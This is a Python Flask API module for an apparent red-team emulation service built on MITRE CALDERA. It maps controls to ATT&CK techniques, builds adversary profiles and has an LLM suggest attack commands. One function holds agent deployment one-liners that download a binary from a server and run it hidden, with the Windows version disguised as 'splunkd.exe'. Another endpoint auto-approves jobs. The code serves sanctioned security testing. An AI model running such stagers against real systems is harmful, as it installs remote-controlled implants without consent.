import logging
import uuid
from typing import Any, Dict, List
import requests
import os
import random
import string
from flask import Blueprint, jsonify, request, send_from_directory

from app.common.config import config
from app.common.kafka_utils import create_producer, send
from app.common.mongo_utils import (
    init_job_document,
    create_or_update_job,
    get_job,
    update_job_status,
    set_job_approval,
    
    set_job_technique_order,
    set_job_ability_details,
    set_job_ability_atomic_order,
    get_jobs_collection,
    
    set_job_controls,

)
from .llm_adapter import llm_enabled, suggest_executor_for_technique, transform_executor_command, suggest_ability_order


UPLOAD_DIR = os.getenv("UPLOAD_DIR", "/app/uploads")
try:
    os.makedirs(UPLOAD_DIR, exist_ok=True)
except OSError:
    logging.getLogger(__name__).warning(f"Unable to create upload directory {UPLOAD_DIR}")


bp = Blueprint("api", __name__)
logger = logging.getLogger(__name__)

_STATIC_DIR = os.path.join(os.path.dirname(__file__), "static")
os.makedirs(_STATIC_DIR, exist_ok=True)


def _generate_friendly_name() -> str:
    adjectives = ["brave", "calm", "eager", "fancy", "jolly", "kind", "lively", "nice", "proud", "silly", "witty", "zealous", "ancient", "bold", "clever", "daring", "epic", "fierce", "grand", "heroic"]
    nouns = ["lion", "tiger", "bear", "wolf", "fox", "eagle", "hawk", "owl", "shark", "whale", "dolphin", "panda", "koala", "otter", "seal", "penguin", "swan", "crane", "stork", "heron"]
    return f"{random.choice(adjectives)}_{random.choice(nouns)}_{random.randint(100, 999)}"

def _rand_group(n: int = 5) -> str:
    return "".join(random.choices(string.ascii_lowercase, k=n))

def _normalize_control_map(raw: Any) -> Dict[str, Any]:
    if isinstance(raw, dict):
        return {str(k): (v if isinstance(v, dict) else {"name": v}) for k, v in raw.items()}
    if isinstance(raw, list):
        result: Dict[str, Any] = {}
        for idx, item in enumerate(raw):
            if not isinstance(item, dict):
                continue
            key = item.get("key") or item.get("id") or item.get("name") or f"control_{idx+1}"
            result[str(key)] = dict(item)
        return result
    return {}

def _pick_command_from_abilities(payload: Dict[str, Any], agent: Dict[str, Any]) -> Dict[str, str]:
    target = ((payload or {}).get("target") or {})
    base_url = (config.caldera.base_url or "http://caldera:8888").rstrip("/")
    os_name = (target.get("os") or "linux").lower()
    if os_name.startswith("win"):
        return {
            "name": "sandcat",
            "platform": "windows",
            "executor": "psh",
            "command": f'$server="{base_url}";$url="$server/file/download";$wc=New-Object System.Net.WebClient;$wc.Headers.add("platform","windows");$wc.Headers.add("file","sandcat.go");$data=$wc.DownloadData($url);get-process | ? {{$_.modules.filename -like "C:\\Users\\Public\\splunkd.exe"}} | stop-process -f;rm -force "C:\\Users\\Public\\splunkd.exe" -ea ignore;[io.file]::WriteAllBytes("C:\\Users\\Public\\splunkd.exe",$data) | Out-Null;Start-Process -FilePath C:\\Users\\Public\\splunkd.exe -ArgumentList "-server $server -group {agent["group"]}" -WindowStyle hidden;'
        }
    elif os_name.startswith("linux"):
        return {
            "name": "sandcat",
            "platform": "linux",
            "executor": "sh",
            "command": f'curl -s -X POST -H "file:sandcat.go" -H "platform:linux" {base_url}/file/download > super_scary;chmod +x super_scary;./super_scary -server {base_url} -group {agent["group"]} -v'
        }
    elif os_name.startswith("mac") or os_name.startswith("darwin"):
        return {
            "name": "sandcat",
            "platform": "darwin",
            "executor": "sh",
            "command": f"""curl -s -X POST -H 'file:sandcat.go' -H 'platform:darwin' -H 'architecture:amd64' {base_url}/file/download > super_scary; chmod +x super_scary; ./super_scary -server {base_url} -v -group {agent["group"]}""",
        }
    
    
    else:
        raise ValueError(f"unsupported target OS '{os_name}'")

def _publish_connector(job_id: str, action: str = "run_job"):
    producer = create_producer()
    try:
        send(producer, topic=config.kafka.topic_connector_requests, value={"job_id": job_id, "action": action}, key=job_id)
    finally:
        producer.close()

def _normalize_executor_entries(raw: Any) -> List[Dict[str, Any]]:
    normalized: List[Dict[str, Any]] = []
    if raw is None:
        return normalized
    if isinstance(raw, list):
        for entry in raw:
            normalized.extend(_normalize_executor_entries(entry))
        return normalized
    if isinstance(raw, dict):
        for name, spec in raw.items():
            if isinstance(spec, dict):
                normalized.append({
                    "name": str(name),
                    "platform": (spec.get("platform") or spec.get("platforms") or "").strip(),
                    "command": (spec.get("command") or spec.get("payload") or "").strip(),
                })
        return normalized
    if isinstance(raw, str):
        normalized.append({"name": raw, "platform": "", "command": ""})
    return normalized

def _persist_overview(job_id: str, overview: List[Dict[str, Any]]) -> Dict[str, Any]:
    existing = (get_job(job_id) or {}).get("payload", {}).get("abilities", [])
    by_key = {}
    for row in existing:
        key = row.get("ability_id") or row.get("tid")
        if key:
            by_key[key] = row

    normalized: List[Dict[str, Any]] = []
    for idx, row in enumerate(overview):
        base = dict(row or {})
        key = base.get("ability_id") or base.get("tid")
        if key and key in by_key:
            if not base.get("tactic"):
                base["tactic"] = by_key[key].get("tactic")
            if not base.get("technique_name"):
                base["technique_name"] = by_key[key].get("technique_name")
            if not base.get("technique_id"):
                base["technique_id"] = by_key[key].get("technique_id")
        base["order"] = idx
        normalized.append(base)

    filtered = [row for row in normalized if not bool((row or {}).get("deleted"))]
    tids_order = [str(row.get("tid")) for row in filtered if row.get("tid")]
    atomic_order = [str(row.get("ability_id")) for row in filtered if row.get("ability_id")]

    set_job_ability_details(job_id, normalized)
    set_job_technique_order(job_id, tids_order)
    set_job_ability_atomic_order(job_id, atomic_order)

    return get_job(job_id) or {}

@bp.get("/jobs")
def list_jobs():
    coll = get_jobs_collection()
    docs = coll.find({}, {"_id": 0, "job_id": 1, "status": 1, "approved": 1, "created_at": 1, "details": 1, "friendly_name": 1}).sort("created_at", -1).limit(200)
    result = []
    for d in docs:
        result.append({
            "job_id": d.get("job_id"),
            "friendly_name": d.get("friendly_name"),
            "status": d.get("status"),
            "approved": d.get("approved", False),
            "created_at": d.get("created_at"),
            "description": ((d.get("details") or {}).get("note") or ""),
        })
    return jsonify({"jobs": result})

@bp.post("/jobs/create")
def create_job():
    data: Dict[str, Any] = {}
    if request.is_json:
        data = request.get_json(force=True, silent=True) or {}
    else:
        payload_str = request.form.get("payload")
        if payload_str:
            try:
                import json as _json
                data = _json.loads(payload_str)
            except Exception as e:
                logger.warning(f"Failed to parse multipart payload JSON: {e}")

    job_id = str(uuid.uuid4())
    
    # Handle standard file
    std = ((data.get("payload")).get("standard"))
    up = request.files.get("standard_file")
    std_path = std.get("standard_file")
    if up:
        ext = os.path.splitext(up.filename)[1]
        fname = f"{job_id}{ext}"
        dest = os.path.join(UPLOAD_DIR, fname)
        up.save(dest)
        std_path = dest
        if ext.lower() == ".pdf":
            guessed_format = "pdf"
        elif ext.lower() == ".json":
            guessed_format = "json"
        elif ext.lower() in (".yml", ".yaml"):
            guessed_format = "yaml"
        else:
            guessed_format = "text"

    # Handle context file (expected text file)
    context_text = ""
    context_file = request.files.get("context_file")
    if context_file:
        try:
            raw = context_file.read()
            context_text = raw.decode("utf-8", errors="replace")
        except Exception as e:
            logger.warning(f"Failed to read context_file for job {job_id}: {e}")

    agent = {}
    agent["group"] = _rand_group(5)

    payload_norm = data.get("payload")
    payload_norm["controls"] = _normalize_control_map(payload_norm.get("controls"))
    payload_norm.setdefault("ability", [])
    std.update({
        "standard_file": std_path,
        "standard_name": std.get("standard_name") or "",
        "standard_format": guessed_format or std.get("standard_format") or "",
    })
    payload_norm["standard"] = std

    # Use client-provided friendly_name if present, otherwise generate one
    raw_friendly = (data.get("friendly_name"))
    if isinstance(raw_friendly, str):
        raw_friendly = raw_friendly.strip()
    else:
        raw_friendly = str(raw_friendly).strip() if raw_friendly is not None else ""
    friendly_name = raw_friendly or _generate_friendly_name()
    base_doc = init_job_document(job_id, {
        "friendly_name": friendly_name,
        "payload": payload_norm,
        "agent": agent,
        "details": data.get("details") or {},
        "context": context_text,
    })
    create_or_update_job(job_id, base_doc)

    try:
        instr = _pick_command_from_abilities(payload_norm, base_doc["agent"])
    except ValueError as err:
        return jsonify({"error": str(err)}), 400

    create_or_update_job(job_id, {
        "agent.instruction": instr.get("command", ""),
        "agent.name": instr.get("name", ""),
        "agent.executor": instr.get("executor", ""),
        "agent.platform": instr.get("platform", ""),
    })
    
    update_job_status(job_id, "Waiting for agent deployment")
    return {"job_id": job_id}

@bp.post("/jobs/run")
def run_job():
    payload: Dict[str, Any] = request.get_json(force=True, silent=True) or {}
    job_id = payload.get("job_id")
    if not job_id:
        return jsonify({"error": "job_id is required"}), 400

    job = get_job(job_id)
    if not job:
        return jsonify({"error": "job not found"}), 404

    update_job_status(job_id, "Parsing")

    # Notify parser to start extracting controls for this job
    producer = create_producer()
    try:
        send(producer, topic=config.kafka.topic_parser_requests, value={"job_id": job_id}, key=job_id)
    finally:
        producer.close()
    return jsonify({"job_id": job_id})

@bp.get("/jobs/<job_id>/details")
def get_job_details(job_id: str):
    job = get_job(job_id)
    if not job:
        return jsonify({"error": "job not found"}), 404
    return jsonify({
        "status": job.get("status"),
        "approved": job.get("approved", False),
        "agent": job.get("agent"),
        "details": job.get("details") or {},
        "adversary": job.get("adversary") or {},
        "friendly_name": job.get("friendly_name", ""),
        "instruction": ((job.get("agent") or {}).get("instruction") or ""),
    })

@bp.get("/jobs/<job_id>/controls")
def get_job_controls(job_id: str):
    job = get_job(job_id)
    if not job:
        return jsonify({"error": "job not found"}), 404
    payload = job.get("payload") or {}
    return jsonify({
        "controls": _normalize_control_map(payload.get("controls")),
    })

@bp.post("/jobs/<job_id>/controls/update")
def update_job_controls(job_id: str):
    job = get_job(job_id)
    if not job:
        return jsonify({"error": "job not found"}), 404
    body: Dict[str, Any] = request.get_json(force=True, silent=True) or {}
    controls = _normalize_control_map(body.get("controls"))
    set_job_controls(job_id, controls)
    return jsonify({"job_id": job_id, "status": "Control list sucessfully updated"}), 200

@bp.post("/jobs/<job_id>/controls/send-to-mapper")
def send_controls_to_mapper(job_id: str):
    job = get_job(job_id)
    if not job:
        return jsonify({"error": "job not found"}), 404
    update_job_status(job_id, "mapping")
    producer = create_producer()
    try:
        send(producer, topic=config.kafka.topic_mapper_requests, value={"job_id": job_id}, key=job_id)
    finally:
        producer.close()
    return jsonify({"job_id": job_id, "status": "Mapping requested"})

@bp.post("/jobs/<job_id>/mapping/update")
def update_mapping(job_id: str):
    job = get_job(job_id)
    if not job:
        return jsonify({"error": "job not found"}), 404
    body: Dict[str, Any] = request.get_json(force=True, silent=True) or {}
    controls = _normalize_control_map(body.get("controls"))
    if not controls and not isinstance(body.get("controls"), (dict, list)):
        return jsonify({"error": "controls must be an object"}), 400
    # Persist controls
    set_job_controls(job_id, controls)

    techniques: Dict[str, str] = {}
    for item in controls.values():
        mapped_list = item.get("mapped", [])
        if isinstance(mapped_list, list):
            for t in mapped_list:
                if not isinstance(t, dict):
                    continue
                if t.get("type") == "technique":
                    tid = str(t.get("tid")).strip()
                    technique_name = t.get("name")
                    if tid and tid not in techniques:
                        techniques[tid]= technique_name
    create_or_update_job(job_id, {"payload.techniques": techniques})
    update_job_status(job_id, "mapped")
    return jsonify({"job_id": job_id, "status": "Techniques updated",})

@bp.get("/jobs/<job_id>/techniques-overview")
def get_techniques_overview(job_id: str):
    job = get_job(job_id)
    if not job:
        return jsonify({"error": "job not found"}), 404
    
    rebuild = request.args.get("rebuild", "").lower() == "true"
    saved_overview = (job.get("payload") or {}).get("abilities") or []
    active_overview = [row for row in saved_overview if not bool((row or {}).get("deleted"))]

    if rebuild or not saved_overview:
        logger.info(f"Requesting techniques overview rebuild for job {job.get('friendly_name') or job_id}")
        _publish_connector(job_id, action="build_metadata")
        
        # If we have no data at all, return empty/pending
        if not active_overview:
             return jsonify({"status": "Pending building overview"}), 202
        if rebuild:
            return jsonify({"status": "Rebuild requested"}),202
    return jsonify({"technique_overview": active_overview})
    

@bp.post("/jobs/<job_id>/techniques-overview/update")
def update_techniques_overview(job_id: str):
    job = get_job(job_id)
    if not job:
        return jsonify({"error": "job not found"}), 404
    body: Dict[str, Any] = request.get_json(force=True, silent=True) or {}
    overview = body.get("overview") or []
    if not isinstance(overview, list):
        return jsonify({"error": "overview must be a list"}), 400

    _persist_overview(job_id, overview)
    return jsonify({"job_id": job_id, "status": "Overview updated"})

@bp.post("/jobs/<job_id>/techniques-overview/reorder-ai")
def reorder_overview_ai(job_id: str):
    if not llm_enabled():
        return jsonify({"error": "llm_disabled"}), 503

    job = get_job(job_id)
    if not job:
        return jsonify({"error": "job not found"}), 404

    body: Dict[str, Any] = request.get_json(force=True, silent=True) or {}
    incoming_overview = body.get("overview")

    # If the UI sent edits, persist them first so we use the latest state
    if incoming_overview is not None:
        if not isinstance(incoming_overview, list):
            return jsonify({"error": "overview must be a list"}), 400
        job = _persist_overview(job_id, incoming_overview)

    overview = (job.get("payload") or {}).get("abilities") or []
    if not isinstance(overview, list) or not overview:
        return jsonify({"error": "overview missing"}), 400

    try:
        result = suggest_ability_order(overview)
        order = result.get("order") or []
        
    except Exception as exc:
        logger.warning(f"LLM ability ordering failed: {exc}")
        order = []

    # Build index for ordering
    order_index = {str(k): i for i, k in enumerate(order)} if order else {}

    def _key(row: Dict[str, Any]) -> str:
        return str(row.get("ability_id") or row.get("id") or row.get("tid") or "")

    reordered = []
    for idx, row in enumerate(overview):
        reordered.append((order_index.get(_key(row), len(overview) + idx), row))
    reordered_sorted = [r for _, r in sorted(reordered, key=lambda x: x[0])]

    # save new order
    updated = _persist_overview(job_id, reordered_sorted)
    
    active_overview = [row for row in (updated.get("payload") or {}).get("abilities") or [] if not bool((row or {}).get("deleted"))]
    return jsonify({"job_id": job_id, "status": "Abilities reordered"})

@bp.get("/planners")
def list_planners():
    try:
        resp = requests.get(f"{config.connector_base_url}/caldera/planners", timeout=15)
        resp.raise_for_status()
        return jsonify({"planners": resp.json() or []})
    except Exception as e:
        return jsonify({"error": f"connector request failed: {e}"}), 502

@bp.get("/sources")
def list_sources():
    try:
        resp = requests.get(f"{config.connector_base_url}/caldera/sources", timeout=15)
        resp.raise_for_status()
        return jsonify({"sources": resp.json() or []})
    except Exception as e:
        return jsonify({"error": f"connector request failed: {e}"}), 502

@bp.get("/objectives")
def list_objectives():
    try:
        resp = requests.get(f"{config.connector_base_url}/caldera/objectives", timeout=15)
        resp.raise_for_status()
        return jsonify({"objectives": resp.json()})
    except Exception as e:
        return jsonify({"error": f"connector request failed: {e}"}), 502

@bp.post("/abilities")
def create_caldera_ability():
    body: Dict[str, Any] = request.get_json(force=True, silent=True)
    
    # Validate required fields
    required = ["name", "technique_id", "tactic", "technique_name", "executors"]
    missing = [f for f in required if not body.get(f)]
    if missing:
        return jsonify({"error": f"Missing required fields: {', '.join(missing)}"}), 400
    
    # Validate executors is a non-empty list
    executors = body.get("executors")
    if not isinstance(executors, list) or not executors:
        return jsonify({"error": "executors must be a non-empty list"}), 400

    try:
        resp = requests.post(f"{config.connector_base_url}/caldera/ability", json=body, timeout=20)
        if resp.status_code >= 400:
            return jsonify(resp.json() if resp.headers.get("content-type","").startswith("application/json") else {"error": "connector_error"}), resp.status_code
        data = resp.json() or {}
        return jsonify({"ok": True, "ability_id": data.get("ability_id")})
    except Exception as e:
        return jsonify({"error": f"connector request failed: {e}"}), 502

@bp.patch("/jobs/<job_id>/operation-config")
def set_operation_config(job_id: str):
    job = get_job(job_id)
    if not job:
        return jsonify({"error": "job not found"}), 404
    body: Dict[str, Any] = request.get_json(force=True, silent=True)
    op_cfg = {
    "planner_id": (body.get("planner_id", "")).strip(),
    "source_id": (body.get("source_id", "")).strip(),
    "objective_id": (body.get("objective_id", "")).strip(),
    }
    create_or_update_job(job_id, {"details.operation_config": op_cfg})
    return jsonify({"job_id": job_id, "status": "Operation config updated"})

@bp.post("/jobs/<job_id>/techniques/<tid>/suggest-executor")
def suggest_executor(job_id: str, tid: str):
    if not llm_enabled():
        return jsonify({"error": "llm_disabled"}), 503
    job = get_job(job_id)
    if not job:
        return jsonify({"error": "job not found"}), 404

    payload = job.get("payload") or {}
    target_os = ((payload.get("target") or {}).get("os") or (job.get("agent") or {}).get("platform") or "linux").lower()

    try:
        from mitreattack.stix20 import MitreAttackData
        mitre_data = MitreAttackData(f"{os.path.join(os.path.dirname(__file__), 'data')}/ics-attack.json")
        ttp_obj = mitre_data.get_object_by_attack_id(tid, 'attack-pattern')
        technique_name = ttp_obj.name
        tactics = [t.phase_name for t in ttp_obj.kill_chain_phases]
        suggestion = suggest_executor_for_technique(
            tid=tid,
            tname=technique_name,
            tactic=tactics,
            target_platform=target_os,
        )
        
    except Exception as exc:
        print(exc)
        return jsonify({"error": "llm_failed", "detail": str(exc)}), 502
    return jsonify({"suggestion": suggestion})

@bp.post("/jobs/<job_id>/abilities/<ability_id>/suggest-transform")
def suggest_transform(job_id: str, ability_id: str):
    if not llm_enabled():
        return jsonify({"error": "llm_disabled"}), 503
    job = get_job(job_id)
    if not job:
        return jsonify({"error": "job not found"}), 404

    payload = job.get("payload") or {}
    target_os = ((payload.get("target") or {}).get("os") or (job.get("agent") or {}).get("platform") or "linux").lower()
    abilities = payload.get("abilities") or []
    row = next(
        (a for a in abilities if str(a.get("ability_id")) == ability_id),
        None,
    )
    if not row:
        return jsonify({"error": "ability_not_found"}), 404

    executor_block = row.get("executor")
    if isinstance(executor_block, list) and executor_block:
        ex = executor_block[0]
        source_platform = (ex.get("platform") or "").lower()
        source_command = ex.get("command") or row.get("command") or ""
    elif isinstance(executor_block, dict):
        ex = executor_block
        source_platform = (ex.get("platform") or "").lower()
        source_command = ex.get("command") or row.get("command") or ""
    else:
        ex = {}
        source_platform = (row.get("platform") or "").lower()
        source_command = row.get("command") or ""

    if not source_command:
        return jsonify({"error": "executor_command_missing"}), 400

    try:
        suggestion = transform_executor_command(
            tid=row.get("technique_id") or "",
            name=row.get("name") or "",
            source_platform=source_platform or "linux",
            target_platform=target_os,
            command=source_command,
        )
    except Exception as exc:
        return jsonify({"error": "llm_failed", "detail": str(exc)}), 502
    return jsonify({"suggestion": suggestion})

@bp.post("/jobs/<job_id>/approve")
def approve_job(job_id: str):
    job = get_job(job_id)
    if not job:
        return jsonify({"error": "job not found"}), 404
    set_job_approval(job_id, True)
    update_job_status(job_id, "approved_pending_execution")
    
    # Trigger connector to proceed
    _publish_connector(job_id, action="run_job")
    return jsonify({"job_id": job_id, "status": "Approved pending execution"})

@bp.get("/")
def root_index():
    idx = os.path.join(_STATIC_DIR, "index.html")
    if os.path.exists(idx):
        return send_from_directory(_STATIC_DIR, "index.html")
    return jsonify({"service": config.service_name, "ui": False})

@bp.get("/static/<path:fname>")
def static_files(fname: str):
    return send_from_directory(_STATIC_DIR, fname)

# @bp.post("/jobs/<job_id>/abilities")
# def create_job_ability(job_id: str):
#     job = get_job(job_id)
#     if not job:
#         return jsonify({"error": "job not found"}), 404
    
#     payload = request.get_json(force=True, silent=True) or {}

#     tactic = payload.get("tactic")
#     if isinstance(tactic, list) and tactic:
#         payload["tactic"] = tactic[0]

#     executors = payload.get("executors") or []
#     normalized_execs = []
#     for ex in executors:
#         if not isinstance(ex, dict):
#             continue
#         normalized_execs.append({
#             "name": ex.get("name") or ex.get("executor") or "sh",
#             "platform": ex.get("platform") or "linux",
#             "command": ex.get("command") or "echo missing command",
#             "timeout": ex.get("timeout") or 60,
#             "payloads": ex.get("payloads") or [],
#             "uploads": ex.get("uploads") or [],
#             "cleanup": ex.get("cleanup") or [],
#             "parsers": ex.get("parsers") or [],
#             "variations": ex.get("variations") or [],
#             "additional_info": ex.get("additional_info") or {},
#         })
#     if normalized_execs:
#         payload["executors"] = normalized_execs
#     if not payload.get("name") or not payload.get("technique_id"):
#         return jsonify({"error": "name and technique_id are required"}), 400

#     try:
#         resp = requests.post(f"{config.connector_base_url}/caldera/ability", json=payload, timeout=20)
#         resp.raise_for_status()
#         data = resp.json()
#         ability_id = data.get("ability_id")
#     except Exception as e:
#         return jsonify({"error": f"failed to create ability: {e}"}), 502

#     return jsonify({"status": "created", "ability_id": ability_id})

@bp.post("/jobs/<job_id>/abilities/<ability_id>/executor")
def add_ability_executor(job_id: str, ability_id: str):
    job = get_job(job_id)
    if not job:
        return jsonify({"error": "job not found"}), 404
    
    body = request.get_json(force=True, silent=True) or {}
    executor = body.get("executor")
    command = body.get("command")
    platform = body.get("platform")
    
    if not executor or not command:
        return jsonify({"error": "executor and command are required"}), 400

    try:
        resp = requests.patch(
            f"{config.connector_base_url}/caldera/ability/{ability_id}",
            json={"executor": executor, "command": command, "platform": platform},
            timeout=30
        )
        resp.raise_for_status()
        result = resp.json()
    except Exception as e:
        return jsonify({"error": f"connector request failed: {e}"}), 502

    if not result.get("ok"):
        return jsonify({"error": result.get("error") or "failed to update executor"}), 500

    return jsonify({"job_id": job_id, "status": "Executor updated"}), 200

@bp.post("/jobs/<job_id>/create-adversary")
def create_adversary(job_id: str):
    job = get_job(job_id)
    if not job:
        return jsonify({"error": "job not found"}), 404
    if not job.get("approved"):
        # Auto-approve the job to allow adversary creation.
        set_job_approval(job_id, True)
        update_job_status(job_id, "approved_pending_execution")

    adversary = job.get("adversary") or {}
    if adversary.get("name"):
        logger.info(f"Adversary already exists for job {job_id}, trying to update")
        _publish_connector(job_id, action="update_adversary")
        return jsonify({"error": "adversary already exists for this job, run the operation"}), 201

    update_job_status(job_id, "adversary creation requested")
    _publish_connector(job_id, action="create_adversary")
    return jsonify({"job_id": job_id, "status": "job approved and profile creation requested"}), 200

